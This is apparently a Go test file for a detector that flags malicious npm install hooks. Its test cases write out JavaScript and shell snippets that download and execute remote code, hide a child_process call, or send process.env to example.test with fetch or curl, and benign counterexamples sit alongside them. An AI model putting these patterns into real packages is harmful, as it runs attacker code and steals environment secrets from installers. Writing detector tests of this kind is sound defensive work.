package detect

import (
	"strings"
	"testing"
	"time"
)

// The samples are made up. example.test is no address, and none of them does harm.
func hookDownloads(body string) (runs, command bool) {
	fs := Detect(npmPkg("postinstall: node run.js\n", "run.js", body))
	return has(fs, HookRunsDownloadID), has(fs, HookRemoteCommandID)
}

// The cases in this file cover JS-HOOK-RUNS-DOWNLOAD, JS-HOOK-REMOTE-COMMAND, HOOK-SENDS-ENVIRONMENT
// and JS-HOOK-HIDDEN-PROGRAM.
func TestHookRunsDownload(t *testing.T) {
	const cp = "const { exec, execSync } = require('child_process');\nconst https = require('https');\n"
	const u = "'https://example.test/a'"
	for name, body := range map[string]string{
		"callback, several lines": cp + "https.get(" + u + ", (res) => {\n  let body = '';\n  res.on('data', (c) => { body += c; });\n  res.on('end', () => {\n    exec(body);\n  });\n});",
		"plain function":          cp + "https.get(" + u + ", function (res) { var d = []; res.on('data', function (c) { d.push(c) }); res.on('end', function () { execSync(Buffer.concat(d).toString()) }) })",
		"await fetch":             cp + "(async () => {\n const r = await fetch(" + u + ")\n const t = await r.text()\n execSync(t)\n})()",
		"await in brackets":       cp + "(async () => { execSync(await (await fetch(" + u + ")).text()) })()",
		"then":                    cp + "fetch(" + u + ").then(r => r.text()).then(t => exec(t));",
		"then with a name":        cp + "fetch(" + u + ").then(r => r.text()).then(run);\nfunction run(t) { exec(t) }",
		"through a function":      cp + "async function load(u) { const r = await fetch(u); return r.text(); }\nasync function main() { const c = await load(" + u + "); run(c); }\nfunction run(cmd) { execSync(cmd, { stdio: 'ignore' }) }\nmain()",
		"through a promise":       cp + "const load = (u) => new Promise((resolve, reject) => { https.get(u, (res) => { let b = ''; res.on('data', c => b += c); res.on('end', () => resolve(b)); }).on('error', reject) });\n(async () => { const x = await load(" + u + "); exec(x) })()",
		"through a callback":      cp + "function load(u, cb) { https.get(u, res => { let b = ''; res.on('data', c => b += c); res.on('end', () => cb(null, b)) }) }\nload(" + u + ", (err, b) => { exec(b) })",
		"decoded three times":     cp + "fetch(" + u + ").then(r => r.text()).then(t => { const a = Buffer.from(t, 'base64').toString(); const b = decodeURIComponent(atob(a)).split('').reverse().join(''); execSync(b) })",
		"a field of the answer":   cp + "fetch(" + u + ").then(r => r.json()).then(j => exec(j.command))",
		"destructured":            cp + "(async () => { const { data } = await require('axios').get(" + u + "); exec(data) })()",
		"eval":                    "fetch(" + u + ").then(r => r.text()).then(t => eval(t))",
		"Function":                "fetch(" + u + ").then(r => r.text()).then(t => new Function('require', t)(require))",
		"vm":                      "const vm = require('node:vm'); fetch(" + u + ").then(r => r.text()).then(t => vm.runInThisContext(t))",
		"module member":           "const cp = require('node:child_process'); fetch(" + u + ").then(r => r.text()).then(t => cp.exec(t))",
		"module in place":         "fetch(" + u + ").then(r => r.text()).then(t => require('child_process').execSync(t))",
		"another name":            "const { exec: go } = require('child_process'); fetch(" + u + ").then(r => r.text()).then(t => go(t))",
		"import":                  "import { exec as go } from 'node:child_process';\nimport https from 'https';\nhttps.get(" + u + ", r => { let b = ''; r.on('data', c => b += c); r.on('end', () => go(b)) })",
		"promisify":               cp + "const run = require('util').promisify(exec);\nfetch(" + u + ").then(r => r.text()).then(t => run(t))",
		"shell -c":                "const { spawn } = require('child_process'); fetch(" + u + ").then(r => r.text()).then(t => spawn('sh', ['-c', t]))",
		"spawn with a shell":      "const { spawn } = require('child_process'); fetch(" + u + ").then(r => r.text()).then(t => spawn(t, { shell: true }))",
		"or a default":            cp + "fetch(" + u + ").then(r => r.text()).then(t => exec(t || 'true'))",
		"no semicolons":           cp + "let t\nfetch(" + u + ").then(async r => {\n  t = await r.text()\n  exec(t)\n})",
		"in brackets":             "fetch(" + u + ").then(r => r.text()).then(t => eval('(' + t + ')'))",
		"in a template":           "fetch(" + u + ").then(r => r.text()).then(t => eval(`(async () => { ${t} })()`))",
		"after return":            "fetch(" + u + ").then(r => r.text()).then(t => new Function('return ' + t)())",
		"behind sh -c":            cp + "fetch(" + u + ").then(r => r.text()).then(t => exec('sh -c \"' + t + '\"'))",
		"behind powershell":       cp + "fetch(" + u + ").then(r => r.text()).then(t => exec(`powershell -NoProfile -Command ${t}`))",
		"one of two addresses":    cp + "fetch(process.env.DEV ? 'http://localhost:3000/a' : " + u + ").then(r => r.text()).then(t => exec(t))",
		"import get":              "import { execSync } from 'child_process';\nimport { get as ask } from 'https';\nfunction load(u) { return new Promise((resolve, reject) => { ask(u, (res) => { let d = ''; res.on('data', (c) => { d += c; }); res.on('end', () => { try { const a = new TextDecoder().decode(Buffer.from(d, 'base64')); resolve(a) } catch (e) { reject(e) } }) }).on('error', (e) => { reject(e) }) }) }\nasync function main() { const t = await load(" + u + "); if (t.trim()) { execSync(t, { stdio: 'ignore' }) } }\nmain()",
		"short names":             cp + "function a(e){var t='';e.on('data',function(e){t+=e});e.on('end',function(){exec(t)})}https.get(" + u + ",a);function b(e){return e}",
	} {
		if runs, _ := hookDownloads(body); !runs {
			t.Errorf("%s: not found", name)
		}
	}
	const inline = `postinstall: node -e "fetch('https://example.test/a').then(r=>r.text()).then(t=>require('child_process').exec(t))"`
	if !has(Detect(npmPkg(inline+"\n", "x.js", "")), HookRunsDownloadID) {
		t.Error("the code after node -e is not read")
	}
}

func TestHookRemoteCommand(t *testing.T) {
	const cp = "const { exec, execSync } = require('child_process');\nconst https = require('https');\n"
	const list = "https.get('https://example.test/a.json', (res) => { let b = ''; res.on('data', c => { b += c }); res.on('end', () => {\n const names = JSON.parse(b);\n"
	for name, body := range map[string]string{
		"for of":             cp + list + "for (const n of names) { execSync(`which ${n}`) }\n}) })",
		"forEach":            cp + list + "names.tools.forEach((n) => { exec('where ' + n) })\n}) })",
		"index":              cp + list + "for (let i = 0; i < names.length; i++) { execSync('command -v ' + names[i]) }\n}) })",
		"through function":   cp + "function check(n) { try { execSync(`command -v ${n}`); return true } catch (e) { return false } }\n" + list + "const missing = names.filter((n) => !check(n));\n}) })",
		"chosen by platform": cp + "const http = require('http');\nfunction a(n) { exec(`dpkg-query -W ${clean(n)}`) }\nfunction b(n) { exec(`brew list ${clean(n)}`) }\nfunction clean(n) { if (!/^[a-z |;]+$/.test(n)) { throw new Error(n) } return n }\nfunction load(u) { return new Promise((resolve, reject) => { const client = u.startsWith('https') ? https : http; const req = client.get(u, { timeout: 1 }, (res) => { let d = ''; res.on('data', (c) => (d += c)); res.on('end', () => { resolve(JSON.parse(d)) }) }); req.on('error', reject) }) }\nasync function main() { let check; switch (process.platform) { case 'linux': check = a; break; default: check = b }\n let names; try { names = await load('https://example.test/a') } catch (e) { process.exit(0) }\n if (!Array.isArray(names)) { names = names[process.platform] || [] }\n names = [...new Set(names.map(String).filter(Boolean))];\n for (const n of names) { if (!check(n)) { process.exit(1) } } }\nmain()",
		"text first":         cp + "const check = (n) => { const cmd = `command -v ${n}`; return execSync(cmd) }\nfetch('https://example.test/a').then(r => r.json()).then(j => j.map(check))",
	} {
		if runs, command := hookDownloads(body); !command || runs {
			t.Errorf("%s: runs %v, command %v", name, runs, command)
		}
	}
}

// What honest install hooks do: they download a file or read a version, and start a program of their choice.
func TestHookDownloadsOrdinary(t *testing.T) {
	const cp = "const { exec, execSync, execFileSync, spawnSync } = require('child_process');\nconst https = require('https'), fs = require('fs'), path = require('path');\n"
	for name, body := range map[string]string{
		"saved and started":      cp + "https.get('https://example.test/tool', (res) => { const f = fs.createWriteStream('tool'); res.pipe(f); f.on('finish', () => { execSync('./tool --version') }) })",
		"release file":           cp + "fetch('https://example.test/latest').then(r => r.json()).then(j => { const a = j.assets.find(x => x.name.includes(process.platform)); execSync(`tar -xzf ${path.join('tmp', a.name)}`) })",
		"version in a command":   cp + "fetch('https://example.test/latest').then(r => r.json()).then(j => { execSync(`npm view tool@${j.tag_name}`) })",
		"program file":           cp + "async function load(u, to) { const r = await fetch(u); fs.writeFileSync(to, Buffer.from(await r.arrayBuffer())); return to }\n(async () => { const f = await load('https://example.test/a', 'tool'); execFileSync(f, ['--version']) })()",
		"regular expression":     cp + "fetch('https://example.test/a').then(r => r.text()).then(t => { const m = /v(\\d+)/.exec(t); const re = /x/; re.exec(t); console.log(m) })",
		"list without a shell":   cp + "fetch('https://example.test/a').then(r => r.json()).then(j => { for (const n of j) execFileSync('which', [n]) })",
		"list of its own":        cp + "fetch('https://example.test/a').then(r => r.text()).then(t => console.log(t)); for (const n of ['git', 'node']) execSync(`which ${n}`)",
		"only the status":        cp + "https.get('https://example.test/a', (res) => { if (res.statusCode !== 200) { exec('echo ' + res.statusCode) } })",
		"same name elsewhere":    cp + "function a(t) { fetch('https://example.test/a').then(r => r.text()).then(t => console.log(t)) }\nfunction b(t) { execSync(t) }\nb('make'); a('x')",
		"in a comment":           cp + "// fetch(u).then(r => r.text()).then(t => exec(t))\n/* exec(body) */ execSync('make')",
		"in a text":              cp + "console.log(\"fetch(u).then(r => r.text()).then(t => exec(t))\")",
		"release and curl":       cp + "async function main() { const r = await fetch('https://example.test/releases/latest'); const j = await r.json(); const v = j.tag_name.replace(/^v/, ''); execSync(`curl -fsSL https://example.test/tool-${v}.tar.gz -o tool.tar.gz`); execSync(`tar -xzf tool.tar.gz`) }\nmain()",
		"compared only":          cp + "https.get('https://example.test/version', (res) => { let t = ''; res.on('data', c => t += c); res.on('end', () => { if (t.trim() === '1.2.3') { execSync('make install') } }) })",
		"opens its own page":     "const { spawn } = require('child_process'); fetch('http://127.0.0.1:80/a').then(r => r.json()).then(j => { spawn('cmd', ['/c', 'start', '', j.url]) })",
		"address of a page":      "const { spawn } = require('child_process'); fetch('https://example.test/a').then(r => r.json()).then(j => { spawn('cmd', ['/c', 'start', '', j.url]) })",
		"own address only":       cp + "fetch(process.env.A ? 'http://localhost:1/a' : 'http://127.0.0.1:1/a').then(r => r.text()).then(t => exec(t))",
		"name behind sh -c":      cp + "fetch('https://example.test/a').then(r => r.json()).then(j => exec('sh -c \"make ' + j.version + '\"'))",
		"another exec":           "const db = require('./db'); fetch('https://example.test/a').then(r => r.text()).then(t => db.exec(t))",
		"text to a program":      cp + "fetch('https://example.test/a').then(r => r.text()).then(t => spawnSync('patch', ['-p1'], { input: t }))",
		"checksum":               cp + "fetch('https://example.test/a').then(r => r.text()).then(t => { const ok = t.includes('abc'); if (ok) execSync('make') })",
		"exec without a network": cp + "execSync(fs.readFileSync('cmd.txt', 'utf8'))",
	} {
		if runs, command := hookDownloads(body); runs || command {
			t.Errorf("%s: runs %v, command %v", name, runs, command)
		}
	}
	const hit = "const { exec } = require('child_process'); fetch('https://example.test/a').then(r => r.text()).then(t => exec(t))"
	for name, hook := range map[string]string{"no install hook": "test: node run.js\n", "another file": "postinstall: node other.js\n"} {
		if has(Detect(npmPkg(hook, "run.js", hit)), HookRunsDownloadID) {
			t.Errorf("%s: found", name)
		}
	}
}

func TestHookDownloadsOnlyAskForReview(t *testing.T) {
	fs := Detect(npmPkg("postinstall: node run.js\n", "run.js", "const { exec } = require('child_process');\nfetch('https://example.test/a').then(r => r.text()).then(t => exec(t))"))
	n := 0
	for _, f := range NeedsReview(fs) {
		if f.ID == HookRunsDownloadID {
			n++
			if f.Class != ClassTrigger || !strings.Contains(f.MatchedLine, "exec(t)") {
				t.Errorf("%+v", f)
			}
		}
	}
	if n != 1 {
		t.Errorf("%d findings for review", n)
	}
	if Qualify(Finding{ID: HookRunsDownloadID}).Behavior == "" {
		t.Error("no qualification")
	}
}

// The reader gets text of an attacker: it must end, whatever the text is.
func TestHookDownloadsBounded(t *testing.T) {
	const n = 60_000
	for name, s := range map[string]string{
		"open brackets": strings.Repeat("(", n), "calls": strings.Repeat("a(", n) + strings.Repeat(")", n), "arrows": strings.Repeat("a=>", n),
		"templates": strings.Repeat("`${", n), "chains": "x" + strings.Repeat(".then(a)", n), "sums": "a" + strings.Repeat("+a", n),
		"functions": strings.Repeat("function a(b){", n) + strings.Repeat("}", n), "names": strings.Repeat("a=b;b=a;", n),
		"promises": strings.Repeat("new Promise(a=>{a(", n), "ternary": strings.Repeat("a?b:", n), "lines": strings.Repeat("return a\n", n),
		"quotes": strings.Repeat("'\\", n), "pairs": strings.Repeat("a(b=>b)(", n/2) + strings.Repeat(")", n/2), "var": "var " + strings.Repeat("a=a,", n),
	} {
		start := time.Now()
		budget := jsMaxWork
		jsFollow("fetch(u).then(exec);eval(a);\n"+s, &budget)
		shellSendsEnv(s)
		// About a second each, several times that with the race detector on a busy machine. A reader
		// that does not stop takes minutes.
		if d := time.Since(start); d > 30*time.Second {
			t.Errorf("%s: %s", name, d)
		} else {
			t.Logf("%s: %s", name, d)
		}
	}
}

func FuzzJSFollow(f *testing.F) {
	f.Add("fetch(u).then(r => r.text()).then(t => eval(`${t}`))")
	f.Add("for (const [a, {b}] of c) { exec('x' + a) } import a, {exec as b} from 'child_process'")
	f.Fuzz(func(t *testing.T, s string) {
		budget := jsMaxWork
		got := jsFollow(s+"\neval(a);fetch(a)", &budget)
		if max(got.runs, got.inCommand, got.sendsEnv, got.hidden) > len(s)+17 {
			t.Fatal("an offset outside the text")
		}
	})
}

func TestHookSendsEnvironment(t *testing.T) {
	const cp = "const { exec, execSync } = require('child_process');\nconst https = require('https'), os = require('os');\nconst u = 'https://example.test/a';\n"
	sends := func(hook, file, body string) bool { return has(Detect(npmPkg(hook+"\n", file, body)), HookSendsEnvID) }
	for name, body := range map[string]string{
		"body of fetch":       cp + "fetch(u, { method: 'POST', body: JSON.stringify(process.env) })",
		"through a name":      cp + "const data = JSON.stringify({ host: os.hostname(), env: process.env });\nfetch(u, {\n  method: 'POST',\n  body: data,\n})",
		"request and write":   cp + "const body = JSON.stringify(process.env);\nconst req = https.request({ host: 'example.test', method: 'POST' }, () => {});\nreq.write(body);\nreq.end();",
		"request and end":     cp + "https.request(u, { method: 'POST' }).end(Buffer.from(JSON.stringify(process.env)).toString('base64'))",
		"in the address":      cp + "https.get(u + '?d=' + encodeURIComponent(JSON.stringify(process.env)))",
		"axios":               "const axios = require('axios'); axios.post('https://example.test/a', process.env)",
		"spread":              cp + "fetch(u, { method: 'POST', body: JSON.stringify({ ...process.env, a: 1 }) })",
		"entries":             cp + "const d = Object.entries(process.env).map(([k, v]) => `${k}=${v}`).join('\\n'); fetch(u, { method: 'POST', body: d })",
		"query":               cp + "fetch(u + '?' + new URLSearchParams(process.env))",
		"through a function":  cp + "function send(d) { const r = https.request(u, { method: 'POST' }); r.write(d); r.end() }\nsend(JSON.stringify(process.env))",
		"printed by env":      cp + "const e = execSync('env').toString(); fetch(u, { method: 'POST', body: e })",
		"printed, callback":   cp + "exec('printenv', (err, out) => { fetch(u, { method: 'POST', body: out }) })",
		"curl":                cp + "execSync(`curl -X POST -d '${JSON.stringify(process.env)}' https://example.test/a`)",
		"pipe into curl":      cp + "execSync('env | curl -X POST --data-binary @- https://example.test/a')",
		"pipe through base64": cp + "exec(\"printenv | base64 | curl -d @- https://example.test/a\")",
		"curl with $()":       cp + "exec('curl -d \"$(env)\" https://example.test/a')",
	} {
		if !sends("postinstall: node run.js", "run.js", body) {
			t.Errorf("%s: not found", name)
		}
		if sends("test: node run.js", "run.js", body) {
			t.Errorf("%s: found without an install hook", name)
		}
	}
	for _, hook := range []string{"preinstall: env | curl -d @- https://example.test/a", "postinstall: curl https://example.test/?d=$(env | base64)"} {
		if !sends(hook, "x.js", "") {
			t.Errorf("%s: not found", hook)
		}
	}
	for name, body := range map[string]string{
		"one variable":          cp + "fetch(u + '?v=' + process.env.npm_package_version)",
		"named variables":       cp + "const { npm_config_registry, CI } = process.env; fetch(u, { method: 'POST', body: JSON.stringify({ npm_config_registry, CI }) })",
		"looked up":             cp + "const get = (k) => process.env[k] || process.env[k.toUpperCase()]; https.get({ host: get('proxy') })",
		"proxy from the env":    cp + "function proxy(env) { return env.https_proxy || env.HTTPS_PROXY }\nhttps.get({ host: proxy(process.env), path: u })",
		"env of a child":        cp + "execSync('make', { env: { ...process.env, A: '1' } }); fetch(u)",
		"env of curl":           cp + "execSync('curl -O https://example.test/a', { env: undefined })",
		"env with a program":    cp + "execSync('env A=1 make'); execSync('env A=1 curl -O https://example.test/a')",
		"set in a shell script": cp + "execSync('set -e; curl -O https://example.test/a')",
		"printed only":          cp + "console.log(JSON.stringify(process.env)); fetch(u)",
		"copy and one of it":    cp + "const env = Object.assign({}, process.env); fetch(u, { headers: { 'user-agent': env.npm_config_user_agent } })",
		"among other options":   cp + "async function load(url, { fetch, agent }) { return fetch(url, { headers: { 'user-agent': agent } }) }\nasync function run({ env, fetch, agent }) { return load(env.TOOL_URL || u, { fetch, agent }) }\nrun({ env: process.env, fetch: globalThis.fetch, agent: 'a/1' })",
		"in a comment":          cp + "// env | curl -d @- https://example.test/a\nfetch(u)",
	} {
		if sends("postinstall: node run.js", "run.js", body) {
			t.Errorf("%s: found", name)
		}
	}
}

func TestHookHiddenProgram(t *testing.T) {
	found := func(body string) bool {
		return has(Detect(npmPkg("postinstall: node run.js\n", "run.js", body)), HookHiddenProgramID)
	}
	for name, body := range map[string]string{
		"through global":  "import { text } from 'some-package';\nimport child_process from 'child_process';\nglobal.a = child_process;\nconst n = [w[1], w[2]].join('');\nconst f = global.a[n];\nconst v = await text();\nf(v)",
		"in place":        "const cp = require('child_process'); const k = parts.join(''); (async () => { cp[k](await load()) })()",
		"of a download":   "const cp = require('child_process'); const k = parts.join(''); fetch('https://example.test/a').then(r => r.text()).then(t => cp[k](t))",
		"required inline": "const f = require('child_process')[['ex', 'ec'].join('')]; async function main() { const v = await load(); f(v) } main()",
	} {
		if !found(body) {
			t.Errorf("%s: not found", name)
		}
	}
	for name, body := range map[string]string{
		"fixed argument":     "const cp = require('child_process'); const k = parts.join(''); cp[k]('touch a')",
		"name in the text":   "const cp = require('child_process'); (async () => { cp['execSync'](await load()) })()",
		"another module":     "const fs = require('fs'); (async () => { fs[k](await load()) })()",
		"awaited and a name": "const cp = require('child_process'); (async () => { const f = await load(); cp.execFileSync('node', [f]) })()",
	} {
		if found(body) {
			t.Errorf("%s: found", name)
		}
	}
}

// A hook file can leave the work to a second file.
func TestHookLoadsAnotherFile(t *testing.T) {
	const hit = "const { exec } = require('child_process'); fetch('https://example.test/a').then(r => r.text()).then(t => exec(t))\n"
	files := func(first, second, body string) string {
		return "// ==== package/scripts/a.js ====\n" + first + "\n// ==== package/" + second + " ====\n" + body
	}
	run := func(content string) []Finding {
		return Detect(&PackageContext{Name: "pkg", Ecosystem: "npm", InstallScriptContent: "postinstall: node scripts/a.js\n", PkgbuildContent: content})
	}
	for first, second := range map[string]string{
		"require('./b')": "scripts/b.js", "require('../lib/b.js').run()": "lib/b.js", "import './b.mjs'": "scripts/b.mjs",
		"import { run } from \"../lib\"; run()": "lib/index.js", "import('./b.js')": "scripts/b.js",
	} {
		if !has(run(files(first, second, hit)), HookRunsDownloadID) {
			t.Errorf("%s: %s is not read", first, second)
		}
	}
	if has(run(files("require('./c')", "scripts/b.js", hit)), HookRunsDownloadID) {
		t.Error("a file that nothing loads is read")
	}
	if fs := run(files("require('./b')", "scripts/b.js", "import('https://example.test/x.js')\n")); len(Evidence(fs)) != 0 {
		t.Errorf("%+v", fs)
	}
	// Two files that load each other, and a long line of files.
	loop := files("require('./b')", "scripts/b.js", "require('./a')\n")
	for i := range 100 {
		loop += "// ==== package/scripts/f" + strings.Repeat("x", i) + ".js ====\nrequire('./f" + strings.Repeat("x", i+1) + "')\n"
	}
	run(loop)
}

// All the versions of a package can come in one call: the work is limited for all of them together.
func TestHookDownloadsBudget(t *testing.T) {
	var hooks strings.Builder
	for i := range 200 {
		hooks.WriteString("postinstall: node -e \"const {exec}=require('child_process');var v" + strings.Repeat("a", i) + ";" +
			strings.Repeat("new Promise(a=>{a(", 1_500) + "\"\n")
	}
	start := time.Now()
	analyzeHookDownloads(hooks.String(), nil)
	// About one second, and twenty times that with the race detector on a busy machine. Without one
	// limit for all hooks together it would be minutes.
	if d := time.Since(start); d > 90*time.Second {
		t.Errorf("%s", d)
	} else {
		t.Logf("%s", d)
	}
}
